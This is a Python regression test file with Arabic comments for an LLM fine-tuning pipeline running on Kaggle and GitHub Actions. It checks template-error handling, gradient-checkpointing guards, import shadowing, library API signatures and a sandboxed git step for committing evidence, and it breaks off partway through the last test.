    files = [KERNEL, COORD, LIB, WF, os.path.join(SCRIPTS, "m2_run_battery.py"),
             os.path.join(SCRIPTS, "verify_batch24_evidence.py"),
             os.path.join(SCRIPTS, "gha_input_guard.py"), os.path.abspath(__file__)]
    ok = all(not pat.search(read(f)) for f in files if os.path.exists(f))
    wf = read(WF)
    ok = ok and "secrets.KAGGLE_KEY" in wf and "secrets.HF_TOKEN" in wf \
        and "add-mask" in wf  # الأسرار عبر البيئة + تمويه فقط — لا قيم في النص
    check("M3C-T10 لا أسرار في ملفات الدفعة (R-35) — الأسرار تصل عبر بيئة السير مع تمويهها فقط", bool(ok))


def t11_template_rejection_fallback():
    """M3C-T11 — إصلاح علّة التشغيل 47533207225 (دفعة 26): جلسة Kaggle فشلت عند
    توكنة بيانات التدريب لأن معالج رفض القالب كان يلتقط ValueError حصرًا بينما
    transformers 5.x يرفع jinja2.exceptions.TemplateError. الفحص سلوكي على
    الدالة الصرفة الموحدة (محاكي أمين لسلوك transformers 5.x المُثبت في سجل
    التشغيل الفعلي) + ساكن على النواة وقناة transformers في العدّاء.

    صنف الاستثناء هنا ليس جزءًا من العقد (العقد هو العلامة النصية حصرًا):
    يُستخدم الصنف الحقيقي TemplateError عند توفر jinja2 (بيئات transformers)،
    وبديل محلي بنفس الاسم عند غيابه (عدّاء الفحص القبلي في GHA لا يثبت jinja2 —
    علّة تشغيل run 47544349772 أصلحها دفعة 26) — كلاهما يثبت أن المعالجة
    بالعلامة النصية لا بصنف بعينه."""
    try:
        from jinja2.exceptions import TemplateError  # الصنف الحقيقي في بيئة transformers
    except ModuleNotFoundError:
        class TemplateError(Exception):  # بديل محلي — العقد نصي لا صنفي
            pass
    import m3_canary_lib as mlib

    THINKING = ("think", "reasoning", "reasoning_content", "think_fast", "think_faster")
    REJECT = ("Assistant message is missing a thinking field. Provide one of: "
              "think, reasoning, reasoning_content, think_fast, think_faster.")

    class FakeTok:
        """محاكي القالب الإلزامي: يرفض رسائل assistant بلا حقل تفكير بنفس رسالة
        transformers 5.x، ويصيّر معرفات حتمية (كل رسالة: طول النص، وassistant
        يُغلَّف بـ[90، 91] كغلاف التفكير، وموجّه التوليد [90، 91]) — بخاصية
        البادئة كما في القوالب الحقيقية."""
        def __init__(self, exc_cls):
            self.exc_cls = exc_cls
            self.rejected = {"full": 0, "prompt": 0}

        def apply_chat_template(self, msgs, tokenize=True, **kw):
            for m in msgs:
                if m.get("role") == "assistant" and not any(k in m for k in THINKING):
                    self.rejected["prompt" if kw.get("add_generation_prompt") else "full"] += 1
                    raise self.exc_cls(REJECT)
            out = []
            for m in msgs:
                if m.get("role") == "assistant":
                    out.extend([90, 91])          # غلاف التفكير قبل المحتوى — خاصية البادئة
                out.append(len(str(m.get("content", ""))))
            if kw.get("add_generation_prompt"):
                out.extend([90, 91])
            return out

    def _ensure(messages):
        out = []
        for m in messages:
            m2 = dict(m)
            if m2.get("role") == "assistant" and not any(k in m2 for k in THINKING):
                m2["think"] = ""
            out.append(m2)
        return out

    def _norm(x):
        return list(x)

    SYSTEM, U1, A1, U2, A2 = "نظام", "سؤال أول", "جواب أول", "سؤال ثان", "جواب ثان"
    msgs = [{"role": "system", "content": SYSTEM},
            {"role": "user", "content": U1}, {"role": "assistant", "content": A1},
            {"role": "user", "content": U2}, {"role": "assistant", "content": A2}]
    prompt_msgs = msgs[:-1]

    # 1) المسار السلوكي الحقيقي: صنف TemplateError (transformers 5.x أو البديل المحلي) — الحقن يعمل.
    # ملاحظة دقيقة: الرفض الأول يقع في ترجمة (الكامل) فلا تصل ترجمة (الموجّه) في
    # المحاولة الأولى أصلًا — إعادة المحاولة الواحدة تُصيّر الاثنين بالحقن (لذلك
    # رفض prompt=0 هو السلوك الصحيح — prompt_msgs جزء من msgs فلا يرفض ما لم يرفض الكامل)
    tok = FakeTok(TemplateError)
    full, prompt = mlib.apply_chat_template_pair(tok, msgs, prompt_msgs,
                                                 _ensure, _norm)
    expected_full = [4, 8, 90, 91, 8, 8, 90, 91, 8]   # النظام+س1+غلاف ج1+س2+غلاف ج2
    expected_prompt = [4, 8, 90, 91, 8, 8, 90, 91]    # نفسه + موجه التوليد
    ok = (tok.rejected == {"full": 1, "prompt": 0}      # رفض واحد ثم نجاح الحقن
          and full == expected_full and prompt == expected_prompt
          and full[:len(prompt)] == prompt             # خاصية البادئة محفوظة
          and prompt[-2:] == [90, 91])                 # موجه التوليد في النهاية
    # المدخلات الأصلية بلا تغيير (لا حقن جانبي): msgs الأصلية ما زالت بلا حقل تفكير
    ok = ok and not any(k in m for m in msgs for k in THINKING)

    # 2) حتمية العقد عبر الأصناف: صنف مخصص غير معروف أيضًا يُعالج بالعلامة النصية
    class VendorTemplateError(Exception):
        pass
    tok2 = FakeTok(VendorTemplateError)
    full2, prompt2 = mlib.apply_chat_template_pair(tok2, msgs, prompt_msgs,
                                                   _ensure, _norm)
    ok = ok and tok2.rejected == {"full": 1, "prompt": 0} \
        and full2 == expected_full and prompt2 == expected_prompt

    # 3) فشل مغلق: خطأ بلا العلامة يُعاد رفعه كما هو (لا ابتلاع ولا محاولة)
    class Boom(RuntimeError):
        pass
    class BoomTok(FakeTok):
        def apply_chat_template(self, msgs, tokenize=True, **kw):
            raise Boom("disk error unrelated to template")
    try:
        mlib.apply_chat_template_pair(BoomTok(TemplateError), msgs, prompt_msgs,
                                      _ensure, _norm)
        raised_other = False
    except Boom:
        raised_other = True
    ok = ok and raised_other

    # 4) فشل مغلق: خطأ بالعلامة لكن بلا رسائل assistant لحقنها — إعادة المحاولة
    #    ترفع من جديد (لا نجاح زائف ولا حلقة لا نهائية)
    user_only = [{"role": "system", "content": SYSTEM}, {"role": "user", "content": U1}]
    class GhostTok(FakeTok):
        """يرفض حتى بلا assistant (علة أخرى تحمل العلامة نفسها) — الحقن لا يصلحها"""
        def apply_chat_template(self, msgs, tokenize=True, **kw):
            raise TemplateError(REJECT)
    try:
        mlib.apply_chat_template_pair(GhostTok(TemplateError), user_only, user_only,
                                      _ensure, _norm)
        ghost_propagated = False
    except TemplateError:
        ghost_propagated = True
    ok = ok and ghost_propagated

    # 5) ساكن — النواة تستخدم الدالة الموحدة ولا يبقى فيها التقاط ValueError:
    k = read(KERNEL)
    # (دفعة 32 — المعالجة الموحدة في المكتبة الصرفة بنفس العقد، والنواة تستدعيها؛
    # فحص «صفر except ValueError» يُحصر بمنطقة التوكنة (mlib.apply_chat_template_pair)
    # لا بالنواة كلها — nvidia_free_gib يستخدم except ValueError مشروعًا لقراءة CSV)
    tok_region = k[k.find("def build_training_data"):k.find("def save_checkpoint")]
    ok = ok and "mlib.apply_chat_template_pair" in k and "except ValueError" not in tok_region

    # 6) ساكن — قناة transformers في العدّاء بنفس العقد (توسيع الصنف + العلامة)،
    #    وقناة gguf كما هي (llama.cpp يرفع ValueError فعلاً — بلا مساس)
    b = read(os.path.join(SCRIPTS, "m2_run_battery.py"))
    tc = b.split("class TransformersChannel")[1].split("class GGUFChannel")[0]
    ok = ok and "except Exception as e:" in tc \
        and "THINKING_FIELD_MISSING not in str(e)" in tc \
        and "except ValueError" not in tc \
        and "except ValueError" in b.split("class GGUFChannel")[1].split("class ZaiChannel")[0]

    check("M3C-T11 إصلاح علّة التشغيل 47533207225: رفض قالب التفكير الإلزامي يُلتقط بأي صنف استثناء "
          "(TemplateError من transformers 5.x وأصناف المورّدين) بالعلامة النصية حصرًا — حقن واحد "
          "وإعادة محاولة واحدة وبادئة محفوظة ومدخلات بلا مساس، وكل خطأ آخر يُعاد رفعه فاشلًا مغلقًا، "
          "والنواة وقناة transformers على العقد الموحد وgguf بلا مساس", bool(ok))


def t12_run47544601370_failure_chain_fixes():
    """M3C-T12 — إصلاح سلسلة علل التشغيل الفعلي 47544601370 (دفعة 27) +
    الفصل الحقيقي بين المراحل بعمليات مستقلة (دفعة 32 — أمر المالك: «لا
    تعتمد على empty_cache وحده باعتباره حلًا لاحتجاز سياق CUDA»).

    السلسلة الأصلية: OOM عند خطوة 1 (وضع training غائب) ← القياس البعدي مات
    براحة عملية الأب (10.28GiB محتجزة) ← رفع المحول مات ب400 (base_model محلي).
    فحص ساكن على النواة والسير وسلوكي على المحلل الفعلي للعدّاء."""
    import subprocess
    k = read(KERNEL)
    # (1) وضع training قبل الحلقة + وضع eval قبل فحص التوليد (داخل ابن التدريب)
    i_train = k.find("model.train()")
    i_loop = k.find("while opt_steps_done < TARGET_OPT_STEPS:")
    i_eval = k.find("model.eval()")
    i_gen = k.find("model.generate(input_ids=s_ids")
    ok = 0 < i_train < i_loop and i_loop < i_eval < i_gen
    ok = ok and '"model_train_mode": train_mode_active' in k \
        and '"gradient_checkpointing_active": gc_layers_active' in k
    # (2/دفعة 32) الفصل الحقيقي: التدريب عملية بنت تنتهي بالكامل (لا train_phase
    # داخلية في الأب) والسائق يطلقها ب--phase train ويقيس الذاكرة الحرة عبر
    # nvidia-smi (بلا سياق CUDA له أبدًا) قبل التقييم البعدي المستقل
    ok = ok and '"--phase", "train"' in k and '"--phase", "resume-verify"' in k
    ok = ok and "def train_phase():" not in k and "tp = train_phase()" not in k
    ok = ok and "train_phase_process" in k and "memory_freed_for_after_eval" in k
    ok = ok and "nvidia_free_gib" in k and "torch.cuda.mem_get_info" in k
    ok = ok and k.count("trainable = None") == 1 \
        and k.count("scheduler = None") == 1 \
        and "torch.cuda.synchronize()" in k \
        and k.count("torch.cuda.empty_cache()") >= 2
    # ميزانية صريحة للقياس البعدي من النواة (دفعة 31: محسوبة من الحرة المقيسة —
    # ودفعة 32: المقيس عبر nvidia-smi بعد انتهاء عملية التدريب بالكامل)
    ok = ok and 'f"{child_budget:g}"' in k and "child_gpu_budget" in k
    # (3) تصحيح base_model في بطاقة المحول داخل النواة (دفعة 28: عبر المكتبة
    # الصرفة لكلا الشكلين بتحقق مقروء ورفع عند عدم التطابق)
    ok = ok and "mlib.fix_adapter_card_base_model(card, MODEL_REPO)" in k \
        and "mlib.adapter_card_base_model" in k \
        and "بطاقة المحول base_model غير صالحة" in k \
        and '"readme_fixed": readme_fixed' in k
    # (2/3-سلوكي) قناة transformers في العدّاء: الوسيط مسجل في المحلل الفعلي
    # ويبني قاموس max_memory الصريح عند تمريره
    src_b = read(os.path.join(SCRIPTS, "m2_run_battery.py"))
    ok = ok and "max_gpu_gib=None" in src_b and '"--max-gpu-gib"' in src_b \
        and "max_gpu_gib=args.max_gpu_gib" in src_b \
        and 'kw["max_memory"] = {i: int(max_gpu_gib * 2 ** 30)' in src_b
    help_out = subprocess.run(
        [sys.executable, os.path.join(SCRIPTS, "m2_run_battery.py"), "--help"],
        capture_output=True, text=True, timeout=60).stdout
    ok = ok and "--max-gpu-gib" in help_out
    # (3) الحرس في السير: الحرس الموحّد (دفعة 32 — علّة التشغيل 47754398100)
    # عبر المكتبة الصرفة لكلا دليلي الرفع (المحول ونقطة التحقق) بتحقق مقروء
    # ورفع عند عدم التطابق — يحمي جمع نواة قديمة بcollect_only
    wf = read(WF)
    ok = ok and "mlib.sanitize_dir_model_card" in wf \
        and "guard_card(adapter_dir)" in wf \
        and "guard_card(ckpt_dir)" in wf \
        and "حُرست بطاقة" in wf
    # التوافق الخلفي: القناتان القديمتان لم تُمسا (سلوك افتراضي بلا وسيط)
    ok = ok and "class GGUFChannel" in src_b and "class ZaiChannel" in src_b
    check("M3C-T12 إصلاح سلسلة 47544601370 + الفصل الحقيقي (دفعة 32): وضع training "
          "قبل الحلقة + التدريب عملية بنت تنتهي بالكامل (--phase train — لا "
          "train_phase داخلية) والسائق بلا سياق CUDA يقيس الذاكرة الحرة عبر "
          "nvidia-smi ويطلق التقييم البعدي المستقل بميزانية محسوبة + base_model "
          "بمعرف المستودع في النواة والسير — بلا مساس بالقناتين القديمتين", bool(ok))


def t13_gc_fail_closed_guard():
    """M3C-T13 — حارس Gradient Checkpointing المغلق (دفعة 28 — مراجعة مستقلة
    للالتزام d3a4f3c: gc_layers_active كانت تُقاس وتُسجل بلا فرض شرط فشل مغلق
    عند False، وany() كانت تكفيها طبقة واحدة مفعّلة، وbackward كان مكشوفًا
    لOOM، وبطاقة base_model كانت تُوثق بلا تحقق مقروء). سلوكي على المكتبة
    الصرفة بلا torch وساكن على النواة."""
    import m3_canary_lib as mlib
    k = read(KERNEL)

    class Mod:  # وحدة وهمية بلا torch — اختبار صرف للمكتبة
        def __init__(self, gc=None, training=True):
            self.training = training
            if gc is not None:
                self.gradient_checkpointing = gc

        def modules(self):
            return [self]

    # (1) التقرير الهيكلي: كل الطبقات القادرة يجب أن تكون مفعّلة — لا any
    r_all = mlib.gc_activation_report(Mod(gc=True))
    r_off = mlib.gc_activation_report(Mod(gc=False))
    r_noattr = mlib.gc_activation_report(Mod(gc=None))

    class TwoLayers:  # طبقتان قادرتان إحداهما فقط مفعّلة — حالة المراجعة بعينها
        def modules(self):
            return [self, Mod(gc=True), Mod(gc=False)]

    r_partial = mlib.gc_activation_report(TwoLayers())
    ok = (r_all["gc_layers_active"] is True and r_all["gc_active_layers"] == 1
          and r_all["train_mode"] is True
          and r_off["gc_layers_active"] is False
          and r_noattr["gc_layers_active"] is False
          and r_partial["gc_layers_active"] is False   # any() القديمة كانت ستمر هنا
          and r_partial["gc_capable_layers"] == 2
          and r_partial["gc_active_layers"] == 1
          and r_partial["inactive_layer_examples"])

    # (2) الحارس المغلق: كل حالة ناقصة تُرفض بسبب مسرد — والكاملة وحدها تنجح
    blocked = [
        mlib.gc_training_guard(False, True, 64),    # وضع training غائب
        mlib.gc_training_guard(True, False, 64),     # تفعيل الطبقات غائب
        mlib.gc_training_guard(True, True, 0),        # صفر نداءات checkpoint فعلية
        mlib.gc_training_guard(True, True, None),     # لا مسبار أصلًا
        mlib.gc_training_guard(True, True, "x"),      # قراءة غير صالحة
    ]
    ok = ok and all((not ok_) and reason for ok_, reason in blocked)
    passed, reason = mlib.gc_training_guard(True, True, 17)
    ok = ok and passed and bool(reason)

    # (3) سلوكي على البطاقة: كلا الشكلين يُصحح ويُتحقق مقروءًا — والفشل مغلق
    one = "---\nbase_model: /tmp/jais32b-local\nlibrary_name: peft\n---\n"
    lst = "---\nbase_model:\n- /tmp/jais32b-local\nlibrary_name: peft\n---\n"
    good = "---\nbase_model: inception42/Jais-3-32B\nlibrary_name: peft\n---\n"
    f1, d1 = mlib.fix_adapter_card_base_model(one, "inception42/Jais-3-32B")
    f2, d2 = mlib.fix_adapter_card_base_model(lst, "inception42/Jais-3-32B")
    f3, d3 = mlib.fix_adapter_card_base_model(good, "inception42/Jais-3-32B")
    miss = mlib.fix_adapter_card_base_model("---\nlibrary_name: peft\n---\n", "x/y")
    ok = ok and d1 and mlib.adapter_card_base_model(f1) == "inception42/Jais-3-32B"
    ok = ok and d2 and mlib.adapter_card_base_model(f2) == "inception42/Jais-3-32B" \
        and "/tmp" not in f2
    ok = ok and (not d3) and f3 == good
    ok = ok and mlib.adapter_card_base_model("no field here") is None \
        and mlib.adapter_card_base_model(lst) == ["/tmp/jais32b-local"] \
        and miss[1] is False  # لا حقل أصلًا: لا اختلاق — النواة ترفع بالتحقق

    # (4) ساكن على النواة: التوصيل الكامل (حقن مسبار محصٍ + حارس + رفع + دليل)
    i_train = k.find("model.train()")
    i_guard = k.find("mlib.gc_training_guard(")
    i_raise = k.find("حارس التدريب المغلق")
    i_loop = k.find("while opt_steps_done < TARGET_OPT_STEPS:")
    ok = ok and 0 < i_train < i_guard < i_loop and 0 < i_raise < i_loop
    # (دفعة 31 — التوصيل صار بالسمة الصحيحة بعد التفعيل لا بوسيط API ملغو:
    # تفعيل بالوسائط الموثقة ثم mlib.inject_gc_probe الذي يفوّض للدالة الأصلية)
    i_enable = k.find("model.gradient_checkpointing_enable(")
    i_inject = k.find("mlib.inject_gc_probe(model, gc_probe)")
    ok = ok and 0 < i_enable < i_inject < i_train \
        and "gradient_checkpointing_kwargs={\"use_reentrant\": False}" in k \
        and "gradient_checkpointing_func=" not in k \
        and 'gc_probe["checkpoint_calls"]' in k \
        and "mlib.gc_activation_report(model)" in k \
        and '"gc_probe_checkpoint_calls": gc_probe_calls' in k \
        and '"gradient_checkpointing_active": gc_layers_active' in k \
        and '"model_train_mode": train_mode_active' in k \
        and '"gc_capable_layers": gc_report["gc_capable_layers"]' in k \
        and 'save_evidence("gc_proof", {' in k          # دليل مستقل قبل الحلقة
    ok = ok and '"gc_probe_wrapped_layers": gc_injection["gc_probe_wrapped_layers"]' in k \
        and '"gc_probe_injection_complete": gc_injection["gc_probe_injection_complete"]' in k
    # التمريرة الأمامية القصيرة موجودة وتوثق طولها وتستعمل بيانات التوكنة
    ok = ok and 'probe_ids = torch.tensor([tokenized[0]["input_ids"][:8]]' in k \
        and '"gc_probe_seq_len": int(probe_ids.shape[1])' in k
    # (5) ساكن: backward محمي من OOM كالforward (إعادة الحساب تفض الذاكرة)
    ok = ok and k.count("loss.backward()") == 1 \
        and "OOM في backward" in k \
        and k.count("isinstance(e, torch.cuda.OutOfMemoryError)") == 2
    # (6) ساكن: التحقق المغلق للبطاقة داخل النواة (قراءة بعد كتابة + رفع)
    ok = ok and "بطاقة المحول base_model غير صالحة بعد التصحيح" in k \
        and '"readme_verified": readme_base_model == MODEL_REPO' in k
    check("M3C-T13 حارس Gradient Checkpointing مغلق (مراجعة d3a4f3c): تقرير "
          "كل-الطبقات لا any + مسبار نداءات checkpoint الفعلية + حارس يمنع بدء "
          "التدريب بلا إثبات (كل حالة ناقصة تُرفض بسبب مسرد) + دليل gc_proof مستقل "
          "+ backward محمي من OOM + بطاقة base_model بكلا شكليها مصححة من "
          "المكتبة ومتحققة مقروءة (فشل مغلق) — سلوكي على المكتبة الصرفة وساكن "
          "على النواة", bool(ok))


def t14_torch_shadowing_regression():
    """M3C-T14 — إصلاح علّة التشغيل الفعلي 47582834631 (دفعة 29): استيراد
    torch.utils.checkpoint داخل train_phase جعل torch اسمًا محليًا للدالة
    كلها فانفجر torch.float16 بخطأ UnboundLocalError قبل أي تحميل (موت النواة
    بعد 32.7 دقيقة: بيئة+تنزيل+قياس قبلي ثم موت عند bnb_4bit_compute_dtype).
    سلوكي: إثبات نمط العلّة وإثبات الشكل المصلح في محاكاة مكتفية بstdlib —
    ساكن AST: لا استيراد مجردًا لtorch داخل أي دالة في النواة أبدًا."""
    import ast
    k = read(KERNEL)

    # (1) سلوكي — نمط العلّة بعينه (module-level import x + استخدام قبل
    # import x.y داخل الدالة) ينتج UnboundLocalError فعليًا عند الاستدعاء:
    buggy_ns = {}
    exec("import json\n"
         "def f():\n"
         "    a = json.dumps({})\n"      # استخدام يسبق الاستيراد المحلي
         "    import json.tool\n"        # يربط json محليًا لدالة f كلها
         "    return a\n", buggy_ns)
    try:
        buggy_ns["f"]()
        raised = None
    except UnboundLocalError as e:
        raised = str(e)
    ok = raised is not None and "json" in raised

    # (2) سلوكي — الشكل المصلح (الاستيراد على مستوى الوحدة) يعمل:
    fixed_ns = {}
    exec("import json\n"
         "import json.tool\n"            # مستوى الوحدة — لا تظليل محلي
         "def f():\n"
         "    a = json.dumps({})\n"
         "    return (a, json.tool.__name__)\n", fixed_ns)
    a_out, tool_name = fixed_ns["f"]()
    ok = ok and a_out == "{}" and tool_name == "json.tool"

    # (3) ساكن AST — لا استيراد مجردًا (بلا as) لاسم جذر torch داخل أي دالة
    # في النواة (أي import torch / import torch.utils.checkpoint داخل دالة
    # يظلل اسم الوحدة — علة 47582834631): 
    tree = ast.parse(k)
    shadowing = []
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            for sub in ast.walk(node):
                if isinstance(sub, ast.Import):
                    for alias in sub.names:
                        if alias.asname is None and alias.name.split(".")[0] == "torch":
                            shadowing.append((node.name, sub.lineno, alias.name))
    ok = ok and not shadowing

    # (4/دفعة 32) ساكن — الاستيرادات الثقيلة كلها داخل حارس الطور على مستوى
    # الوحدة: if PHASE != "all": — السائق (all) لا يستورد torch قط (لا سياق
    # CUDA يحتجز الذاكرة) بينما الأبناء يستوردون كل العدة (بعد تثبيت السائق).
    def _top_imports(body):
        out = []
        for n in body:
            if isinstance(n, ast.Import):
                out.extend((a.name, n.lineno) for a in n.names)
            elif isinstance(n, (ast.Try, ast.If)):
                out.extend(_top_imports(n.body))
        return out
    tops = _top_imports(tree.body)
    names_top = [n for n, _ in tops]
    torch_line = next((ln for n, ln in tops if n == "torch"), None)
    tuc_line = next((ln for n, ln in tops if n == "torch.utils.checkpoint"), None)
    ok = ok and "torch" in names_top and "torch.utils.checkpoint" in names_top \
        and torch_line is not None and tuc_line is not None and tuc_line > torch_line
    # حارس الطور يسبق الاستيرادات (سطر الحارس قبل سطر الاستيراد — بالأسطر لا
    # بالإزاحات الحرفية: أسطر AST مقابل إزاحة find لا تُخلط أبدًا)
    guard_idx = k.find('if PHASE != "all":')
    guard_line = k[:guard_idx].count("\n") + 1 if guard_idx >= 0 else -1
    ok = ok and 0 < guard_line < torch_line

    # (5) ساكن — مرجع المسبار نفسه لم يتغير في جوهره (العداد counter dict
    # يُمرر إلى mlib.inject_gc_probe الذي يفوّض للدالة الأصلية المبنية داخليًا
    # من torch.utils.checkpoint.checkpoint — لا استدعاء مباشر في النواة بعد
    # إصلاح دفعة 31: الاستيراد على مستوى الوحدة حارس عقد فقط)
    ok = ok and "import torch.utils.checkpoint" in k \
        and "mlib.inject_gc_probe(model, gc_probe)" in k \
        and "gradient_checkpointing_func=" not in k

    check("M3C-T14 إصلاح UnboundLocalError (علّة التشغيل 47582834631): "
          "النمط الخاطئ يُثبت فشله سلوكيًا (UnboundLocalError فعلي في محاكاة "
          "stdlib) والشكل المصلح يعمل + ساكن AST: صفر استيراد مجرد لtorch "
          "داخل أي دالة في النواة + الاستيراد على مستوى الوحدة بعد import torch "
          "+ مسبار دفعة 28 سليم بلا مساس", bool(ok))


def t15_gc_api_signature_regression():
    """M3C-T15 — اختبار انحدار دائم لتوافق واجهات المكتبات (دفعة 31 — علّة
    التشغيل 6 47602964399: TypeError لأن gradient_checkpointing_func ليس وسيطًا
    في gradient_checkpointing_enable لtransformers 5.20.2). توثق العقد من
    المصدر المثبَت (modeling_utils.py:3109-3148): التوقيع
    (gradient_checkpointing_kwargs=None, every_n_layers=1, offload=False)
    والدالة المحصية تُبنى داخليًا partial(checkpoint, **kwargs) وتُنسخ إلى
    _gradient_checkpointing_func على كل طبقة قادرة (modeling_layers.py:110).
    سلوكي على عقد صنف مماثل للتوقيع الفعلي (لا torch محليًا) + ساكن على
    النواة (وسائط التفعيل موثقة حصرًا والحقن بعدها) + الميكانيكا الحية
    الكاملة بنموذج صغير حقيقي على CPU في scripts/m3_gc_mechanics_cpu.py
    (الأخير يتطلب torch/transformers مثبتة — يعمل هنا قراءة-فقط على وجوده
    في المستودع وعلى دليل تنفيذه الملتزم إن وُجد)."""
    import inspect as _inspect
    import m3_canary_lib as mlib
    k = read(KERNEL)
    src_lib = read(LIB)

    # (1) سلوكي — صنف العقد بتوقيع 5.20.2 الحرفي: الوسيط الملغو يرفع
    # TypeError فعليًا (نفس علّة التشغيل 6) — والنمط المصلح (تفعيل بالوسائط
    # الموثقة + حقن السمة) يعمل ويحصي ويحرس
    class CapableLayer:
        gradient_checkpointing = True

        def __init__(self):
            self._gradient_checkpointing_func = lambda fn, *a, **kw: fn(*a, **kw)

    class Model5x:
        """عقد التوقيع الحرفي من المصدر المثبت — وينسخ دالة حديثة لكل طبقة
        عند التفعيل تمامًا ك_set_gradient_checkpointing في 5.20.2 (partial
        جديد لكل استدعاء): هذا ما يجعل الحقن قبل التفعيل يُطمس فعليًا."""

        def __init__(self):
            self.training = False
            self._layers = [CapableLayer(), CapableLayer()]

        def modules(self):
            return [self] + self._layers

        def gradient_checkpointing_enable(self, gradient_checkpointing_kwargs=None,
                                          every_n_layers=1, offload=False):
            # عقد 5.20.2 الحرفي من المصدر — أي وسيط آخر يرفع TypeError (السلوك
            # الفعلي لباثون نفسه — لا نختلق فشلًا)، والتفعيل ينسخ دالة حديثة
            # لكل طبقة (كpartial(checkpoint, **kwargs) في المكتبة)
            self._kwargs = gradient_checkpointing_kwargs
            for m in self._layers:
                m.gradient_checkpointing = True
                m._gradient_checkpointing_func = (
                    lambda fn, *a, _kw=gradient_checkpointing_kwargs, **kwa:
                    fn(*a, **kwa))

    model = Model5x()
    type_err = None
    try:
        model.gradient_checkpointing_enable(
            gradient_checkpointing_func=lambda *a, **kw: None)  # نمط دفعة 28 الملغو
    except TypeError as e:
        type_err = str(e)
    ok = type_err is not None and "gradient_checkpointing_func" in type_err

    # النمط المصلح على العقد نفسه: تفعيل ثم حقن ثم عدّ نداءات فعلية
    model.gradient_checkpointing_enable(
        gradient_checkpointing_kwargs={"use_reentrant": False})
    counter = {"checkpoint_calls": 0}
    inj = mlib.inject_gc_probe(model, counter)
    model.training = True
    for layer in model._layers:
        layer._gradient_checkpointing_func(lambda: 1)
    ok = ok and counter["checkpoint_calls"] == 2 \
        and inj["gc_probe_wrapped_layers"] == 2 \
        and inj["gc_probe_injection_complete"] is True

    # الحقن قبل التفعيل لا يُحسب (عقد النواة: التفعيل ثم الحقن — الترتيب ملزم)
    model2 = Model5x()
    probe2 = {"checkpoint_calls": 0}
    mlib.inject_gc_probe(model2, probe2)   # قبل التفعيل: سمات الدالة غير موجودة بعد
    model2.gradient_checkpointing_enable(
        gradient_checkpointing_kwargs={"use_reentrant": False})
    model2.training = True
    for layer in model2._layers:
        layer._gradient_checkpointing_func(lambda: 1)
    ok = ok and probe2["checkpoint_calls"] == 0  # التفعيل طمس الغلاف — عداد صفر

    # (2) ساكن على النواة: صفر وسائط غير موثقة في نداء التفعيل + الترتيب
    enable_call = k[k.find("model.gradient_checkpointing_enable("):
                    k.find("model.gradient_checkpointing_enable(") + 200]
    allowed = ("gradient_checkpointing_kwargs", "every_n_layers", "offload")
    import re as _re
    kwargs_used = _re.findall(r"(\w+)=", enable_call[:enable_call.find(")")])
    ok = ok and all(kw in allowed for kw in kwargs_used) \
        and k.find("model.gradient_checkpointing_enable(") \
        < k.find("mlib.inject_gc_probe(model, gc_probe)")

    # (3) ساكن على المكتبة: الدوال الجديدة موجودة موثقة (حقن/تسلسل تحرير/
    # ميزانية ابن/وتيرة/سقف VRAM) — عقد دفعة 31 كاملًا
    ok = ok and "def inject_gc_probe(model, counter):" in src_lib \
        and "def gpu_release_sequence():" in src_lib \
        and "def child_gpu_budget(" in src_lib \
        and "def throughput_feasibility(" in src_lib \
        and "def vram_cap_assessment(" in src_lib

    # (4) ساكن على سكربت الميكانيكا الحية: موجود في المستودع ويتحقق كل
    # المطلوب (المهمة 2) — وتوثيق تنفيذه الملتزم إن وُجد (قراءة-فقط)
    mech = os.path.join(SCRIPTS, "m3_gc_mechanics_cpu.py")
    ok = ok and os.path.isfile(mech)
    if ok:
        msrc = read(mech)
        ok = ok and "GradientCheckpointingLayer" in msrc \
            and "gradient_checkpointing_func" in msrc \
            and "run6_typeerror_reproduced" in msrc \
            and "no_torch_shadowing" in msrc \
            and "inject_gc_probe" in msrc
    gc_evidence = os.path.join(RES_M3, "gc-mechanics-cpu-r1.json")
    live_proof = None
    if os.path.isfile(gc_evidence):
        try:
            live_proof = json.loads(read(gc_evidence))
        except ValueError:
            live_proof = None
    ok = ok and live_proof is not None \
        and live_proof.get("overall_mechanics_pass") is True \
        and live_proof.get("n_checks") == 18 \
        and live_proof.get("n_failed_checks") == 0 \
        and "run6_bug_reproduction" in (live_proof.get("stages") or {})

    check("M3C-T15 توافق واجهات المكتبات (علّة التشغيل 6 — TypeError دفعة 28): "
          "الوسيط الملغو يرفع TypeError فعليًا على عقد التوقيع الحرفي والنمط "
          "المصلح (تفعيل بالوسائط الموثقة ثم حقن السمة بعد التفعيل) يحصي "
          "ويحرس + الترتيب الملزم مُثبت (الحقن قبل التفعيل يُطمس — عداد صفر) "
          "+ ساكن: صفر وسائط غير موثقة في نداء النواة + الميكانيكا الحية "
          "بنموذج صغير على CPU (m3_gc_mechanics_cpu.py) موجودة بدليل تنفيذ "
          "ملتزم 18/18", bool(ok))


def t16_evidence_commit_fail_closed():
    """M3C-T16 — إصلاح خطوة التزام الأدلة في السير (دفعة 31 — الضعف الموثق
    بدفعة 29 §3): الحلقة القديمة «git pull --rebase origin main && git push
    && break» تبتلع فشل الدفع (آخر أمر في الحلقة sleep يعيد 0 فتنجح الخطوة
    بلا دفع — فُقد توثيق التشغيل 5 بتعارض rebase مع 7867c21)، ولا تعالج
    تعارض ملفات الأدلة الاسمية بين تشغيلين متزامنين. الإصلاح: سكربت
    scripts/kaggle/m3_evidence_commit.py — يُختبر هنا بمستودعات رملية حقيقية
    (bare origin + clone) في كل حالة: نجاح، تعارض git (الأحدث يفوز)، استنفاد
    المحاولات (فشل صريح + رقعة احتياطية — لا فقد أدلة)، غياب الدليل (نواة
    ناجحة = فشل مغلق؛ نواة فاشلة = تحذير)، وإثبات نمط العلّة القديم نفسه
    (الحلقة القديمة تخرج 0 عند فشل كل الدفعات — السكربت الجديد يخرج 1)."""
    import shutil
    import subprocess
    import tempfile
    ev_script = os.path.join(SCRIPTS, "kaggle", "m3_evidence_commit.py")
    ok = os.path.isfile(ev_script)
    base = tempfile.mkdtemp(prefix="m3c-t16-")
    try:
        # ---- بناء الرملية: origin (bare) + clone عليه initial commit
        origin = os.path.join(base, "origin.git")
        repo = os.path.join(base, "work")
        subprocess.run(["git", "init", "--bare", "-q", "-b", "main", origin],
                       check=True, capture_output=True)
        subprocess.run(["git", "clone", "-q", origin, repo],
                       check=True, capture_output=True)
        with open(os.path.join(repo, "README.md"), "w", encoding="utf-8") as f:
            f.write("sandbox\n")
        subprocess.run(["git", "-C", repo, "add", "README.md"], check=True)
